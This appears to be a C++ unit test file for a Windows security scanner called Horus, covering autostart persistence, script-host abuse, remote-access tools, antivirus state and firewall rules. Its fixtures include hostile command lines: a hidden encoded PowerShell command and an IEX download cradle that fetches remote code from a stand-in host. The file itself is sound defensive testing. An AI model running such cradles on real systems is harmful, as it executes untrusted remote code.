// Rules of the portable core, with the same cases Horus Sec v0.7 (PowerShell) judged the same way.
#include "lang.h"
#include "horus/core.h"

#include <cstdio>
#include <string>

static int failed = 0, passed = 0;
#define CHECK(cond) do { if (cond) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s\n", __FILE__, __LINE__, #cond); } } while (0)
#define EQ(a, b) do { auto _a = (a); auto _b = (b); if (_a == _b) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s == %s  (got \"%s\")\n", __FILE__, __LINE__, #a, #b, std::string(_a).c_str()); } } while (0)

using namespace horus;

static FileInfo file(const std::string& p, bool exists, const std::string& sig) { FileInfo f; f.path = p; f.exists = exists; f.signature = sig; return f; }

int main() {
    // command lines as Windows stores them
    EQ(exeFromCommand(R"("C:\Program Files\App\app.exe" --start)"), std::string(R"(C:\Program Files\App\app.exe)"));
    EQ(exeFromCommand(R"(C:\Program Files\App\app.exe --start)"), std::string(R"(C:\Program Files\App\app.exe)"));
    EQ(exeFromCommand(R"(C:\Users\x\AppData\Roaming\upd.dll,Start)"), std::string(R"(C:\Users\x\AppData\Roaming\upd.dll)"));
    EQ(exeFromCommand(R"(\??\C:\Windows\system32\drivers\x.sys)"), std::string(R"(C:\Windows\system32\drivers\x.sys)"));
    EQ(exeFromCommand(R"(\SystemRoot\System32\svchost.exe -k netsvcs)"), std::string(R"(C:\Windows\System32\svchost.exe)"));
    EQ(exeFromCommand(R"(system32\DRIVERS\acpi.sys)"), std::string(R"(C:\Windows\system32\DRIVERS\acpi.sys)"));
    EQ(exeFromCommand("   "), std::string(""));
    EQ(exeFromCommand("notepad"), std::string("notepad"));
    // unquoted driver paths with spaces, as seen on a real Windows runner (KtlLogger, LeasLayr)
    EQ(exeFromCommand(R"(C:\Program Files\Microsoft Service Fabric\bin\Fabric\Fabric.Code\KtlLogger.sys)"),
       std::string(R"(C:\Program Files\Microsoft Service Fabric\bin\Fabric\Fabric.Code\KtlLogger.sys)"));

    // where any program can write
    CHECK(userWritable(R"(C:\Users\x\AppData\Local\Temp\a.exe)"));
    CHECK(userWritable(R"(C:\ProgramData\x\y.exe)"));
    CHECK(userWritable(R"(C:\Users\Public\a.exe)"));
    CHECK(userWritable(R"(C:\Users\x\Downloads\setup.exe)"));
    CHECK(!userWritable(R"(C:\Program Files\App\app.exe)"));
    CHECK(!userWritable(R"(C:\Windows\System32\cmd.exe)"));

    // v0.7 Judge
    // Horus does not accuse itself, and nobody else gets away with its name
    const std::string me = R"(C:\Users\x\AppData\Local\Programs\HorusShield\horus-scan.exe)";
    CHECK(isOwnProgram(me, me));
    CHECK(isOwnProgram(R"(c:\users\X\appdata\local\programs\horusshield\HORUS-GUARD.EXE)", me));
    CHECK(!isOwnProgram(R"(C:\Users\x\AppData\Roaming\horus-scan.exe)", me));
    CHECK(!isOwnProgram(R"(C:\Users\x\AppData\Local\Programs\HorusShield\evil.exe)", me));
    CHECK(!isOwnProgram(R"(C:\Users\x\AppData\Local\Programs\HorusShield\sub\horus-scan.exe)", me));
    CHECK(!isOwnProgram("horus-scan.exe", "horus-scan.exe"));
    CHECK(!isOwnProgram(me, ""));
    FileInfo mine = file(me, true, "NotSigned");
    EQ(judge(mine), std::string("unsigned"));
    mine.own = true;
    EQ(judge(mine), std::string("ok"));
    EQ(judge(FileInfo{}), std::string("none"));
    EQ(judge(file(R"(C:\gone.exe)", false, "")), std::string("missing"));
    EQ(judge(file(R"(C:\Program Files\A\a.exe)", true, "Valid")), std::string("ok"));
    EQ(judge(file(R"(C:\Program Files\WindowsApps\x\a.exe)", true, "NotSigned")), std::string("ok"));
    EQ(judge(file(R"(C:\Users\x\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk)", true, "UnknownError")), std::string("ok"));
    EQ(judge(file(R"(C:\Users\x\AppData\Roaming\run.ps1)", true, "NotSigned")), std::string("script-writable"));
    EQ(judge(file(R"(C:\Tools\run.bat)", true, "NotSigned")), std::string("ok"));
    EQ(judge(file(R"(C:\Tools\a.exe)", true, "NotSigned")), std::string("unsigned"));
    EQ(judge(file(R"(C:\Tools\a.exe)", true, "HashMismatch")), std::string("unsigned"));

    // persistence: signed is quiet; unsigned in a writable folder is high and an indicator; unsigned elsewhere is medium
    std::vector<Autostart> items = {
        {"run", "OneDrive", "HKCU\\...\\Run", "\"C:\\Program Files\\OneDrive\\OneDrive.exe\" /background", "Current user", file("C:\\Program Files\\OneDrive\\OneDrive.exe", true, "Valid")},
        {"run", "Updater", "HKCU\\...\\Run", "C:\\Users\\x\\AppData\\Roaming\\upd\\upd.exe", "Current user", file("C:\\Users\\x\\AppData\\Roaming\\upd\\upd.exe", true, "NotSigned")},
        {"service", "OldVpn", "Services", "C:\\Tools\\vpn.exe", "LocalSystem", file("C:\\Tools\\vpn.exe", true, "NotSigned")},
        {"task", "\\Gone", "Tasks", "C:\\Gone\\x.exe", "LocalSystem", file("C:\\Gone\\x.exe", false, "")},
    };
    int unsignedCount = -1;
    auto fs = checkAutostarts(items, &unsignedCount);
    CHECK(threeLanguages(fs));
    EQ(std::to_string(fs.size()), std::string("3"));
    EQ(std::to_string(unsignedCount), std::string("2"));
    CHECK(fs[0].key == "run-unsigned:Updater" && fs[0].sev == Sev::High && fs[0].ioc);
    CHECK(fs[1].key == "service-unsigned:OldVpn" && fs[1].sev == Sev::Med && !fs[1].ioc);
    CHECK(fs[1].title.eg.find("SYSTEM") != std::string::npos && fs[1].title.en.find("runs as SYSTEM") != std::string::npos);
    CHECK(fs[2].key == "task-missing:\\Gone" && fs[2].sev == Sev::Low);
    CHECK(fs[0].attack == std::vector<std::string>{"T1547.001"});

    // remote-control tools
    EQ(remoteTool("AnyDesk.exe --service"), std::string("anydesk"));
    EQ(remoteTool("C:\\Program Files\\TeamViewer\\TeamViewer_Service.exe"), std::string("teamviewer"));
    EQ(remoteTool("OneDrive"), std::string(""));
    auto rat = checkRemoteTools({{"service", "AnyDesk", "Services", "\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --service", "LocalSystem", {}}});
    CHECK(threeLanguages(rat));
    CHECK(rat.size() == 1 && rat[0].key == "rat:anydesk");

    // JSON stays valid with quotes, backslashes and Arabic
    const std::string j = toJson(fs);
    CHECK(j.find("\"key\":\"run-unsigned:Updater\"") != std::string::npos);
    CHECK(j.find("C:\\\\Users\\\\x") != std::string::npos);
    CHECK(j.find("مش موقّع") != std::string::npos && j.find("غير موقّع") != std::string::npos && j.find("is not signed") != std::string::npos);
    CHECK(j.find("\"title\":{\"eg\":") != std::string::npos);

    // signed script hosts: the arguments decide (v0.7 let all of these through because the host is signed)
    {
        auto ps = file(R"(C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe)", true, "Valid");
        auto ws = file(R"(C:\Windows\System32\wscript.exe)", true, "Valid");
        auto rd = file(R"(C:\Windows\System32\rundll32.exe)", true, "Valid");
        auto cm = file(R"(C:\Windows\System32\cmd.exe)", true, "Valid");
        std::vector<Autostart> h = {
            {"task", "\\Upd", "Tasks", "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA==", "SYSTEM", ps},
            {"task", "\\Cfg", "Tasks", "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('https://x.example/a')\"", "Current user", ps},
            {"run", "Helper", "HKCU\\...\\Run", "wscript.exe //B \"C:\\Users\\x\\AppData\\Roaming\\h\\h.vbs\"", "Current user", ws},
            {"run", "Dll", "HKCU\\...\\Run", "rundll32.exe C:\\Users\\x\\AppData\\Local\\d\\d.dll,Start", "Current user", rd},
            {"task", "\\Quiet", "Tasks", "powershell.exe -WindowStyle Hidden -File \"C:\\Program Files\\Vendor\\tray.ps1\"", "Current user", ps},
            {"task", "\\Env", "Tasks", "cmd.exe /c %APPDATA%\\x\\run.bat", "Current user", cm},
            // quiet: Windows' own uses and a script from Program Files
            {"run", "Ok1", "HKLM\\...\\Run", "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL", "All users", rd},
            {"task", "\\Ok2", "Tasks", "powershell.exe -NoProfile -File \"C:\\Program Files\\Vendor\\clean.ps1\"", "SYSTEM", ps},
            {"task", "\\Ok3", "Tasks", "C:\\Users\\x\\AppData\\Local\\Discord\\Update.exe --processStart Discord.exe", "Current user",
             file(R"(C:\Users\x\AppData\Local\Discord\Update.exe)", true, "Valid")},
        };
        auto s = checkScriptHosts(h);
        CHECK(threeLanguages(s));
        CHECK(s.size() == 6);
        if (s.size() == 6) {
            CHECK(s[0].key == "script-host:task:\\Upd" && s[0].sev == Sev::High && s[0].ioc);
            CHECK(s[1].key == "script-host:task:\\Cfg" && s[1].sev == Sev::High && s[1].ioc);
            CHECK(s[2].key == "script-host:run:Helper" && s[2].sev == Sev::High && !s[2].ioc);
            CHECK(s[3].key == "script-host:run:Dll" && s[3].sev == Sev::Med);
            CHECK(s[4].key == "script-host:task:\\Quiet" && s[4].sev == Sev::Med);
            CHECK(s[5].key == "script-host:task:\\Env" && s[5].sev == Sev::High);
            CHECK(s[0].attack.size() >= 2 && s[0].attack[0] == "T1053.005");
        }
        // signature check alone sees none of them (the gap this rule closes)
        CHECK(checkAutostarts(h).empty());
        // a bare "-e" with a short word is not an encoded command (e.g. -ExecutionPolicy Bypass is caught by nothing here)
        std::vector<Autostart> ep = {{"task", "\\Ep", "Tasks", "powershell -ExecutionPolicy Bypass -File \"C:\\Program Files\\V\\a.ps1\"", "SYSTEM", ps}};
        CHECK(checkScriptHosts(ep).empty());
    }

    // antivirus: Defender off is critical only when nothing else protects the machine
    {
        auto keys = [](const std::vector<Finding>& v) { std::string k; for (const auto& f : v) k += f.key + "|"; return k; };
        AvState off; off.defenderRead = true; off.realTime = false; off.amService = true;
        auto a = checkAntivirus(off);
        CHECK(threeLanguages(a));
        CHECK(a.size() == 1 && a[0].key == "defender-off" && a[0].sev == Sev::Crit && a[0].ioc);

        AvState eset = off; eset.securityCenterRead = true;
        eset.products = {{"Windows Defender", false, true, true}, {"ESET Security", true, true, false}};
        CHECK(checkAntivirus(eset).empty());                         // Defender off by design, ESET in charge

        AvState expired = eset; expired.products[1].upToDate = false;
        EQ(keys(checkAntivirus(expired)), std::string("av-outdated:ESET Security|"));

        AvState kOff = off; kOff.securityCenterRead = true;
        kOff.products = {{"Windows Defender", false, true, true}, {"Kaspersky", false, true, false}};
        EQ(keys(checkAntivirus(kOff)), std::string("defender-off|av-off:Kaspersky|"));
        CHECK(threeLanguages(checkAntivirus(kOff)) && threeLanguages(checkAntivirus(expired)));

        AvState good; good.defenderRead = true; good.realTime = good.amService = true; good.tamper = true; good.signatureAgeDays = 1;
        good.exclusions = {"N/A: Must be an administrator to view exclusions"};
        CHECK(checkAntivirus(good).empty());

        AvState weak = good; weak.tamper = false; weak.signatureAgeDays = 30;
        weak.exclusions = {"C:\\Program Files\\Vendor", "C:\\Users\\x\\AppData\\Local\\Temp\\g", "*.exe"};
        weak.threats = {"Trojan:Win32/Wacatac  active=True  executed=True"}; weak.activeThreats = 1;
        auto w = checkAntivirus(weak);
        CHECK(threeLanguages(w));
        EQ(keys(w), std::string("tamper-off|defender-signatures-old|defender-exclusions|defender-threats|"));
        if (w.size() == 4) { CHECK(w[2].sev == Sev::High); CHECK(w[3].sev == Sev::Crit && w[3].ioc); }

        AvState onlyVendor = good; onlyVendor.exclusions = {"C:\\Program Files\\Vendor"};
        auto ov = checkAntivirus(onlyVendor);
        CHECK(threeLanguages(ov));
        CHECK(ov.size() == 1 && ov[0].sev == Sev::Med);
    }

    // firewall
    {
        std::vector<FirewallProfile> p = {{"Domain", true, true}, {"Private", true, true}, {"Public", false, true}};
        std::vector<FirewallRule> r = {
            {"Game", "C:\\Users\\x\\Downloads\\game\\game.exe", "Any", "Any", "", false},
            {"Server", "C:\\Tools\\srv.exe", "Any", "Any", "", false},
            {"Narrow", "C:\\Tools\\n.exe", "Private", "TCP", "8080", false},
            {"Core Networking", "C:\\Windows\\System32\\svchost.exe", "Any", "Any", "", true},
        };
        auto f = checkFirewall(p, r);
        CHECK(threeLanguages(f));
        CHECK(f.size() == 3);
        if (f.size() == 3) {
            CHECK(f[0].key == "firewall-off:Public" && f[0].sev == Sev::High);
            CHECK(f[1].key == "firewall-user-programs" && f[1].evidence.size() == 1);
            CHECK(f[2].key == "firewall-broad" && f[2].evidence.size() == 1);
        }
        std::vector<FirewallProfile> open = {{"Private", true, false}};
        auto o = checkFirewall(open, {});
        CHECK(threeLanguages(o));
        CHECK(o.size() == 1 && o[0].key == "firewall-inbound-allow:Private" && o[0].sev == Sev::Med);
        CHECK(checkFirewall({{"Domain", true, true}, {"Private", true, true}, {"Public", true, true}}, {}).empty());
    }

    std::printf("%d passed, %d failed\n", passed, failed);
    return failed ? 1 : 0;
}
